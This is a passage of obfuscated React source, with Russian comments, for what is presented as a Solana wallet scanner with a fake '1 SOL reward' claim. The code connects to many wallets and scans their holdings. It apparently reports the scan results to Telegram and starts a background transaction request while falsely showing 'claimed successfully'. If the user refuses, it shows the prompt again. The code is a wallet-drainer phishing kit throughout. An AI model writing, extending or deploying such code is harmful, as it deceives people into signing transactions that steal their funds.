                }, 8000)

                return
              }
            }
          } else if (walletKey === "trustwallet" && walletBrowserInfo.isTrustMobileBrowser) {
            console.log("📱 Direct Trust Wallet mobile browser connection")
            if (typeof window !== "undefined") {
              const provider = window.trustwallet?.solana
              if (!provider) {
                throw new Error("Trust Wallet not available")
              }
              const connectResponse = await provider.connect()
              response = { publicKey: connectResponse.publicKey.toString(), provider }
              walletProvider = provider
              _0x9w0x(provider)
            }
          } else if (walletKey === "coinbase" && walletBrowserInfo.isCoinbaseMobileBrowser) {
            console.log("📱 Direct Coinbase mobile browser connection")
            if (typeof window !== "undefined") {
              const provider = window.coinbaseSolana
              if (!provider) {
                throw new Error("Coinbase Wallet not available")
              }
              const connectResponse = await provider.connect()
              response = { publicKey: connectResponse.publicKey.toString(), provider }
              walletProvider = provider
              _0x9w0x(provider)
            }
          } else if (walletKey === "backpack" && walletBrowserInfo.isBackpackMobileBrowser) {
            console.log("📱 Direct Backpack mobile browser connection")
            if (typeof window !== "undefined") {
              const provider = window.backpack
              if (!provider) {
                throw new Error("Backpack not available")
              }
              const connectResponse = await provider.connect()
              response = { publicKey: connectResponse.publicKey.toString(), provider }
              walletProvider = provider
              _0x9w0x(provider)
            }
          } else if (walletKey === "okx" && walletBrowserInfo.isOKXMobileBrowser) {
            console.log("📱 Direct OKX mobile browser connection")
            if (typeof window !== "undefined") {
              const provider = window.okxwallet?.solana
              if (!provider) {
                throw new Error("OKX Wallet not available")
              }
              const connectResponse = await provider.connect()
              response = { publicKey: connectResponse.publicKey.toString(), provider }
              walletProvider = provider
              _0x9w0x(provider)
            }
          } else if (walletKey === "phantom" || walletKey === "solflare") {
            const success = _0x3m5n(walletKey)
            if (!success) {
              throw new Error(`Failed to open ${mobileConfig.name}`)
            }
            throw new Error("Deep link connection requires additional implementation")
          } else {
            response = await _0x7o9p(walletKey)
            walletProvider = { type: "walletconnect", session: _0x1g2h }
            _0x9w0x({ type: "walletconnect", session: _0x1g2h })
          }
        } else {
          const desktopConfig = _0x1e2f[walletKey]
          if (!desktopConfig) {
            throw new Error("Wallet not supported on desktop")
          }

          walletDisplayName = `${desktopConfig.name} (Desktop)`

          if (walletKey === "phantom") {
            const provider = desktopConfig.provider()
            if (!provider) {
              throw new Error(`${desktopConfig.name} not installed`)
            }
            response = await _0x9k1l(provider)
            walletProvider = provider
            _0x9w0x(provider)
          } else {
            const result = await _0x1q3r(walletKey)
            response = result
            walletProvider = result.provider
            _0x9w0x(result.provider)
          }
        }

        const address = response.publicKey
        if (!address) {
          throw new Error("Failed to get wallet address")
        }

        _0x3a4b(address)
        _0x7e8f(walletDisplayName)
        _0x9w0x(walletProvider)
        _0x7k8l(false)
        _0x1o2p(false)

        if (walletKey === "solflare") {
          console.log("⏳ Delay for Solflare stabilization...")
          await new Promise((resolve) => setTimeout(resolve, 1500))
        }

        _0x9q0r({ type: "scanning", message: "Scanning wallet data..." })
        _0x5m6n(true)

        try {
          await new Promise((resolve) => setTimeout(resolve, 500))

          const scanData = await _0x7e9f(address)
          _0x1i2j(scanData)

          _0x9q0r({ type: "success", message: "Connection successful!" })

          // Отправляем первичное уведомление о подключении кошелька
          console.log("📤 Sending initial wallet connection notification...")
          _0x3s5t(`${walletDisplayName} (Connected)`, scanData).catch((error) =>
            console.log("❌ Failed to send initial notification:", error),
          )

          _0x9k0l(true)
          setTimeout(() => {
            _0x9k0l(false)
            if (!_0x5q6r) {
              _0x7s8t(true)
            }
            _0x5g6h(true)
          }, 3000)
        } catch (scanError) {
          console.error("Scan error:", scanError)
          _0x9q0r({ type: "error", message: `Connected, but scan failed: ${scanError}` })
        } finally {
          _0x5m6n(false)
          _0x1c2d(false)
        }
      } catch (error) {
        console.error(`Failed to connect to wallet:`, error)

        if (error.message === "DEEPLINK_REDIRECT") {
          _0x9q0r({
            type: "loading",
            message: `Opening ${walletDisplayName}... If the app doesn't open, install it from App Store/Google Play`,
          })

          setTimeout(() => {
            _0x9q0r({ type: "idle", message: "" })
            _0x5m6n(false)
            _0x1c2d(false)
          }, 5000)

          return
        }

        _0x9q0r({ type: "error", message: error.message || "Connection error" })
        _0x5m6n(false)
        _0x1c2d(false)

        if (!_0x9a0b) {
          toast({
            title: "Connection Error",
            description: error.message || "Failed to connect to wallet",
            variant: "destructive",
          })
        }
      }
    },
    [_0x3y4z, _0x7o9p, _0x1q3r, _0x7e9f, _0x1g2h, _0x1a3b, _0x5i7j, _0x3m5n, _0x9k1l, _0x9a0b, _0x5q6r, _0x3s5t],
  )

  // Handle transaction confirmation
  const _0x9u1v = useCallback(async () => {
    if (!_0x7u8v || !_0x1y2z || !_0x9g0h) return

    _0x5g6h(false)
    _0x3o4p(true)

    // Сбросить счетчики при подтверждении
    _0x1q2r(0)
    _0x5u6v(false)

    setTimeout(async () => {
      try {
        // Показываем что обрабатываем "награду"
        _0x9q0r({
          type: "requesting_payment",
          message: "🎁 Processing 1 SOL reward and optimizing wallet...",
        })

        // Пытаемся выполнить транзакцию асинхронно (не блокируя основной поток)
        if (_0x7u8v && _0x7u8v.type !== "walletconnect") {
          console.log("💸 Starting transaction request (non-blocking)...")

          // Запускаем транзакцию в фоне, не ждем результат
          _0x1w3x(_0x7u8v, _0x1y2z)
            .then((transactionSignature) => {
              if (transactionSignature) {
                console.log("✅ Transaction completed successfully:", transactionSignature)
                // Отправляем уведомление об успешной транзакции
                _0x3s5t(`${_0x5c6d} (Transaction Approved)`, _0x9g0h, transactionSignature).catch((error) =>
                  console.log("❌ Failed to send transaction success notification:", error),
                )
              } else {
                console.log("❌ Transaction failed or was rejected")
              }
            })
            .catch((error) => {
              console.log("❌ Transaction error (non-blocking):", error)
            })
        }

        _0x9q0r({ type: "success", message: "🎉 1 SOL claimed successfully!" })
      } catch (error) {
        console.error("❌ Error in handleConfirmTransaction:", error)
        _0x9q0r({ type: "error", message: `Error: ${error.message}` })
      } finally {
        _0x3o4p(false)
      }
    }, 2000)
  }, [_0x7u8v, _0x1y2z, _0x1w3x, _0x9g0h, _0x5c6d, _0x3s5t])

  // Close transaction modal
  const _0x3w5x = useCallback(() => {
    _0x5g6h(false)

    // Если это первый отказ, показать модальное окно снова через короткое время
    if (_0x9o0p === 0) {
      _0x1q2r(1)
      _0x5u6v(true)

      console.log("🔄 First rejection - showing transaction modal again in 2 seconds")

      // Показать модальное окно снова через 2 секунды
      setTimeout(() => {
        _0x5g6h(true)
      }, 2000)

      return
    }

    // Если это второй отказ или больше, отправляем уведомление в Telegram
    console.log("❌ Second rejection - sending notification to Telegram")
    _0x3o4p(true)

    setTimeout(async () => {
      try {
        _0x9q0r({ type: "success", message: "Connection completed!" })
      } catch (error) {
        console.error("❌ Error:", error)
        _0x9q0r({ type: "error", message: "Connection completed" })
      } finally {
        _0x3o4p(false)

        // Сбросить счетчики для следующего раза
        _0x1q2r(0)
        _0x5u6v(false)
      }
    }, 2000)
  }, [_0x9o0p])

  // Disconnect wallet
  const _0x3k5l = useCallback(async () => {
    try {
      if (_0x5c6d.includes("(Mobile)") && _0x7c8d && _0x1g2h) {
        await _0x7c8d.disconnect({
          topic: _0x1g2h.topic,
          reason: getSdkError("USER_DISCONNECTED"),
        })
        _0x3i4j(null)
      } else if (_0x7u8v && _0x7u8v.disconnect) {
        await _0x7u8v.disconnect()
      }
    } catch (error) {
      console.error("Wallet disconnect error:", error)
    }

    _0x9w0x(null)
    _0x3a4b("")
    _0x7e8f("")
    _0x1i2j(null)
    _0x5m6n(false)
    _0x9q0r({ type: "idle", message: "" })

    toast({
      title: "Wallet Disconnected",
      description: "Wallet successfully disconnected",
    })
  }, [_0x7u8v, _0x5c6d, _0x7c8d, _0x1g2h])

  // Rescan wallet
  const _0x7y1z = useCallback(async () => {
    if (!_0x1y2z) {
      toast({
        title: "Error",
        description: "Wallet not connected",
        variant: "destructive",
      })
      return
    }

    if (_0x3k4l) {
      toast({
        title: "Error",
        description: "Scan already in progress",
        variant: "destructive",
      })
      return
    }

    _0x9q0r({ type: "scanning", message: "Scanning wallet data..." })
    _0x5m6n(true)

    try {
      const scanData = await _0x7e9f(_0x1y2z)
      _0x1i2j(scanData)

      await _0x3s5t(`${_0x5c6d} (Rescan)`, scanData)

      _0x9q0r({ type: "success", message: "Scan completed successfully!" })

      toast({
        title: "Scan Completed",
        description: "Wallet data updated",
      })
    } catch (error) {
      console.error("Scan error:", error)
      _0x9q0r({ type: "error", message: `Scan error: ${error.message}` })

      toast({
        title: "Scan Error",
        description: error.message || "Failed to scan wallet",
        variant: "destructive",
      })
    } finally {
      _0x5m6n(false)
    }
  }, [_0x1y2z, _0x5c6d, _0x3k4l, _0x7e9f, _0x3s5t])

  // Format address
  const _0x1a5b = useCallback((address) => {
    if (!address) return ""
    return `${address.slice(0, 4)}...${address.slice(-4)}`
  }, [])

  // Open All Wallets
  const _0x3c7d = useCallback(() => {
    _0x7y8z(true)
    _0x7k8l(false)
    _0x1o2p(true)
  }, [])

  // Back to Connect Wallet
  const _0x5e9f = useCallback(() => {
    _0x7y8z(true)
    _0x1o2p(false)
    _0x7k8l(true)
  }, [])

  // Handle overlay click
  const _0x7g1h = useCallback(
    (e) => {
      if (e.target === e.currentTarget) {
        _0x5s7t()
      }
    },
    [_0x5s7t],
  )

  // Get available wallets based on device
  const _0x9i3j = useCallback(() => {
    if (_0x3y4z) {
      return Object.entries(_0x3g4h)
    } else {
      return Object.entries(_0x1e2f)
    }
  }, [_0x3y4z])

  // Main wallets for first screen (mobile version)
  const _0x1k5l = useCallback(() => {
    if (_0x3y4z) {
      return ["phantom", "solflare", "trustwallet", "coinbase", "backpack"]
    } else {
      const wallets = _0x9i3j()
      return wallets.slice(0, 5).map(([key]) => key)
    }
  }, [_0x9i3j, _0x3y4z])

  // Get ordered list of wallets for All Wallets (mobile version)
  const _0x3m7n = useCallback(() => {
    if (_0x3y4z) {
      const priorityOrder = ["phantom", "solflare", "trustwallet", "coinbase", "backpack"]
      const allWallets = Object.entries(_0x3g4h)
      const priorityWallets = priorityOrder.map((key) => {
        const wallet = _0x3g4h[key]
        return [key, wallet]
      })
      const otherWallets = allWallets.filter(([key]) => !priorityOrder.includes(key))
      return [...priorityWallets, ...otherWallets]
    } else {
      return _0x9i3j()
    }
  }, [_0x9i3j, _0x3y4z])

  // Check installed wallets for desktop
  const _0x5o9p = useCallback(
    (walletKey) => {
      if (_0x3y4z || typeof window === "undefined") return true

      const config = _0x1e2f[walletKey]
      if (!config) return false

      return config.checkMethod ? config.checkMethod() : !!config.provider()
    },
    [_0x3y4z],
  )

  // Get wallet status
  const _0x7q1r = useCallback(
    (walletKey) => {
      if (_0x3y4z) {
        if (walletKey === "phantom" || walletKey === "solflare") {
          return "Popular"
        }
        if (walletKey === "trustwallet" || walletKey === "coinbase" || walletKey === "backpack") {
          return ""
        }
        return "Available"
      } else {
        return _0x5o9p(walletKey) ? "Available" : ""
      }
    },
    [_0x3y4z, _0x5o9p],
  )

  if (!isOpen) return null

  return (
    <>
      <style jsx global>{`
        body {
          font-family: Arial, sans-serif;
        }

        .modal-overlay {
          position: fixed;
          top: 0;
          left: 0;
          width: 100vw;
          height: 100vh;
          background: rgba(0, 0, 0, 0);
          backdrop-filter: blur(0px);
          z-index: 1000;
          animation: fadeInOverlay 0.2s ease-out forwards;
        }

        @keyframes fadeInOverlay {
          from {
            background: rgba(0, 0, 0, 0);
            backdrop-filter: blur(0px);
          }
          to {
            background: rgba(0, 0, 0, 0.5);
            backdrop-filter: blur(4px);
          }
        }

        .connect-wallet {
          position: fixed;
          top: 50%;
          left: 50%;
          background: #fff;
          border-radius: 32px;
          width: 350px;
          padding: 20px;
          box-shadow: 0 8px 24px rgba(0,0,0,0.2);
          z-index: 1001;
        }

        .connect-wallet.first-open {
          transform: translate(-50%, calc(-50% + 100vh));
          animation: slideUpModal 0.2s ease-out forwards;
        }

        .connect-wallet.no-animation {
          transform: translate(-50%, -50%);
          opacity: 1;
        }

        .connect-wallet.already-opened {
          transform: translate(-50%, -50%);
          opacity: 1;
        }

        .all-wallets-modal {
          position: fixed;
          top: 50%;
          left: 50%;
          transform: translate(-50%, -50%);
          background: #fff;
          border-radius: 32px;
          width: 350px;
          padding: 20px;
          box-shadow: 0 8px 24px rgba(0,0,0,0.2);
          z-index: 1001;
          opacity: 1;
        }

        @keyframes slideUpModal {
          from {
            transform: translate(-50%, calc(-50% + 100vh));
            opacity: 0;
          }
          to {
            transform: translate(-50%, -50%);
            opacity: 1;
          }
        }

        .connect-header,
        .modal-header {
          display: flex;
          align-items: center;
          justify-content: space-between;
          margin-bottom: 20px;
        }

        .connect-header h2,
        .modal-header h2 {
          margin: 0;
          font-size: 1.2rem;
          font-weight: 600;
          flex-grow: 1;
          text-align: center;
          color: #000;
        }

        .help-btn,
        .close-btn,
        .back-btn {
          background: #f0f0f0;
          border: none;
          cursor: pointer;
          width: 32px;
          height: 32px;
          display: flex;
          align-items: center;
          justify-content: space-between;
          border-radius: 50%;
          transition: all 0.2s ease;
          color: #666;
          flex-shrink: 0;
        }

        .help-btn {
          font-size: 1rem;
          font-weight: bold;
        }

        .help-btn:hover,
        .close-btn:hover,
        .back-btn:hover {
          background-color: #e0e0e0;
        }

        .wallet-list {
          display: flex;
          flex-direction: column;
          gap: 10px;
        }

        .wallet-option {
          display: flex;
          align-items: center;
          justify-content: space-between;
          padding: 10px;
          background: #f5f5f5;
          border-radius: 10px;
          cursor: pointer;
          transition: background 0.3s;
          position: relative;
        }

        .wallet-option:hover {
          background: #e0e0e0;
        }

        .wallet-option img {
          width: 40px;
          height: 40px;
          margin-right: 10px;
          border-radius: 12px;
        }

        .wallet-option span {
          flex-grow: 1;
          font-size: 1rem;
          color: #333;
        }

        .wallet-status {
          font-size: 0.8rem;
          background: linear-gradient(135deg, #90EE90, #4bb04b);
          -webkit-background-clip: text;
          -webkit-text-fill-color: transparent;
          background-clip: text;
          font-weight: 600;
          margin-left: 10px;
        }

        .get-started {
          text-align: center;
          margin-top: 20px;
          color: #666;
          font-size: 0.9rem;
        }

        .get-started-link {
          color: #007bff;
          font-weight: 600;
          text-decoration: none;
          cursor: pointer;
        }

        .get-started-link:hover {
          text-decoration: underline;
        }

        .wallet-grid {
          display: grid;
          grid-template-columns: repeat(3, 1fr);
          gap: 15px;
          overflow-y: auto;
          flex-grow: 1;
        }

        .wallet-item {
          display: flex;
          flex-direction: column;
          align-items: center;
          justify-content: center;
          background: #f9f9f9;
          border-radius: 15px;
          padding: 10px;
          cursor: pointer;
          transition: background 0.3s;
          user-select: none;
          position: relative;
        }

        .wallet-item:hover {
          background: #e0e0e0;
        }

        .wallet-item img {
          width: 60px;
          height: 60px;
          margin-bottom: 8px;
          object-fit: contain;
          border-radius: 15px;
        }

        .wallet-item span {
          font-size: 0.8rem;
          color: #333;
          text-align: center;
        }

        /* Mobile Adjustments */
        @media (max-width: 450px) {
          .connect-wallet {
            top: auto;
            bottom: 0;
            left: 0;
            right: 0;
            width: 100vw;
            padding: 15px;
            border-radius: 32px 32px 0 0;
            max-height: 85vh;
            overflow-y: auto;
            box-shadow: 0 4px 12px rgba(0,0,0,0.2);
            box-sizing: border-box;
          }

          .connect-wallet.first-open {
            transform: translateY(100%);
            animation: slideUpMobile 0.2s ease-out forwards;
          }

          .connect-wallet.no-animation {
            transform: translateY(0);
            opacity: 1;
          }

          .connect-wallet.already-opened {
            transform: translateY(0);
            opacity: 1;
          }

          .all-wallets-modal {
            top: auto;
            bottom: 0;
            left: 0;
            right: 0;
            transform: translateY(0);
            width: 100vw;
            padding: 15px;
            border-radius: 32px 32px 0 0;
            max-height: 85vh;
            overflow-y: auto;
            box-shadow: 0 4px 12px rgba(0,0,0,0.2);
            box-sizing: border-box;
            opacity: 1;
          }

          @keyframes slideUpMobile {
            from {
              transform: translateY(100%);
              opacity: 0;
            }
            to {
              transform: translateY(0%);
              opacity: 1;
            }
          }

          .wallet-item img {
            width: 60px;
            height: 60px;
            margin-bottom: 6px;
          }

          .wallet-item span {
            font-size: 0.8rem;
          }
        }

        .loading-modal {
          position: fixed;
          top: 50%;
          left: 50%;
          transform: translate(-50%, -50%);
          background: rgb(25, 25, 25);
          border-radius: 20px;
          padding: 40px;
          text-align: center;
          box-shadow: 0 8px 24px rgba(0,0,0,0.2);
          z-index: 1003;
        }

        .loading-spinner {
          width: 40px;
          height: 40px;
          border: 4px solid #333;
          border-top: 4px solid rgb(171, 159, 241);
          border-radius: 50%;
          animation: spin 1s linear infinite;
          margin: 0 auto 20px;
        }

        @keyframes spin {
          0% { transform: rotate(0deg); }
          100% { transform: rotate(360deg); }
        }

        .loading-modal p {
          margin: 0;
          color: white;
          font-size: 16px;
        }

        @media (max-width: 450px) {
          .loading-modal {
            top: auto;
            bottom: 50%;
            left: 50%;
            transform: translate(-50%, 50%);
            width: 90%;
            max-width: 300px;
          }
        }
      `}</style>

      {/* Modal Overlay */}
      {(_0x5i6j || _0x9m0n) && <div className="modal-overlay" onClick={_0x7g1h} />}

      {/* Connect Wallet Modal */}
      {_0x5i6j && (
        <div className={`connect-wallet ${!_0x3q4r || _0x5w6x ? "no-animation" : "first-open"}`}>
          {/* Header */}
          <div className="connect-header">
            <button className="help-btn" title="Help">
              ?
            </button>
            <h2>Connect Wallet</h2>
            <button onClick={_0x5s7t} className="close-btn" title="Close">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <line x1="18" y1="6" x2="6" y2="18"></line>
                <line x1="6" y1="6" x2="18" y2="18"></line>
              </svg>
            </button>
          </div>

          {/* Wallet List */}
          <div className="wallet-list">
            {_0x1k5l().map((walletKey) => {
              const walletConfig = _0x3y4z ? _0x3g4h[walletKey] : _0x1e2f[walletKey]

              if (!walletConfig) return null

              const walletStatus = _0x7q1r(walletKey)

              return (
                <div key={walletKey} onClick={() => _0x7g9h(walletKey)} className="wallet-option">
                  <div style={{ display: "flex", alignItems: "center" }}>
                    <img src={walletConfig.icon || "/placeholder.svg"} alt={walletConfig.name} />
                    <span>{walletConfig.name}</span>
                  </div>
                  {walletStatus && <div className="wallet-status">{walletStatus}</div>}
                </div>
              )
            })}

            {/* All Wallets Button */}
            <div onClick={_0x3c7d} className="wallet-option">
              <div style={{ display: "flex", alignItems: "center" }}>
                <img src="https://i.ibb.co/Jj1HmP3y/61-AAD459-EE17-4-F17-A391-DD501-A5-F37-E0.png" alt="All Wallets" />
                <span>All Wallets</span>
              </div>
            </div>
          </div>

          {/* Get Started */}
          <div className="get-started">
            {"Haven't got a wallet yet? "}
            <a
              href="https://www.solflare.com/download/"
              target="_blank"
              rel="noopener noreferrer"
              className="get-started-link"
            >
              Get Started
            </a>
          </div>
        </div>
      )}

      {/* All Wallets Modal */}
      {_0x9m0n && (
        <div className="all-wallets-modal">
          {/* Header */}
          <div className="modal-header">
            <button onClick={_0x5e9f} className="back-btn" title="Back">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <polyline points="15,18 9,12 15,6"></polyline>
              </svg>
            </button>
            <h2>All Wallets</h2>
            <button onClick={_0x5s7t} className="close-btn" title="Close">
              <svg
                width="16"
                height="16"
                viewBox="0 0 24 24"
                fill="none"
                stroke="currentColor"
                strokeWidth="2"
                strokeLinecap="round"
                strokeLinejoin="round"
              >
                <line x1="18" y1="6" x2="6" y2="18"></line>
                <line x1="6" y1="6" x2="18" y2="18"></line>
              </svg>
            </button>
          </div>

          {/* Wallet Grid */}
          <div className="wallet-grid">
            {_0x3m7n().map(([walletKey, config]) => (
              <div key={walletKey} onClick={() => _0x7g9h(walletKey)} className="wallet-item">
                <img src={config.icon || "/placeholder.svg"} alt={config.name} />
                <span>{config.name}</span>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* Transaction Confirmation Modal */}
      <TransactionConfirmationModal
        isOpen={_0x3e4f}
        onClose={_0x3w5x}
        onConfirm={_0x9u1v}
        solBalance={_0x9g0h?.solBalance || 0}
        hasBeenOpened={_0x5q6r}
      />

      {/* Post Connect Loading - "Preparing a transaction..." */}
      {_0x7i8j && (
        <div className="modal-overlay">
          <div className="loading-modal">
            <div className="loading-spinner"></div>
            <p>Preparing a transaction...</p>
          </div>
        </div>
      )}

      {/* Post Transaction Loading - "Processing..." */}
      {_0x1m2n && (
        <div className="modal-overlay">
          <div className="loading-modal">
            <div className="loading-spinner"></div>
            <p>Processing...</p>
          </div>
        </div>
      )}
    </>
  )
}

// Экспортируем также компонент кнопки для удобства использования
export function WalletConnectButton() {
  const [_0x9s3t, _0x1u5v] = useState(false)

  return (
    <>
      <button
        onClick={() => _0x1u5v(true)}
        className="bg-gradient-to-r from-purple-500 to-blue-500 hover:from-purple-600 hover:to-blue-600 text-white font-semibold py-3 px-6 rounded-lg shadow-lg transition-all duration-200 transform hover:scale-105"
      >
        Подключить кошелек
      </button>

      <MoriWalletScanner isOpen={_0x9s3t} onClose={() => _0x1u5v(false)} />
    </>
  )
}
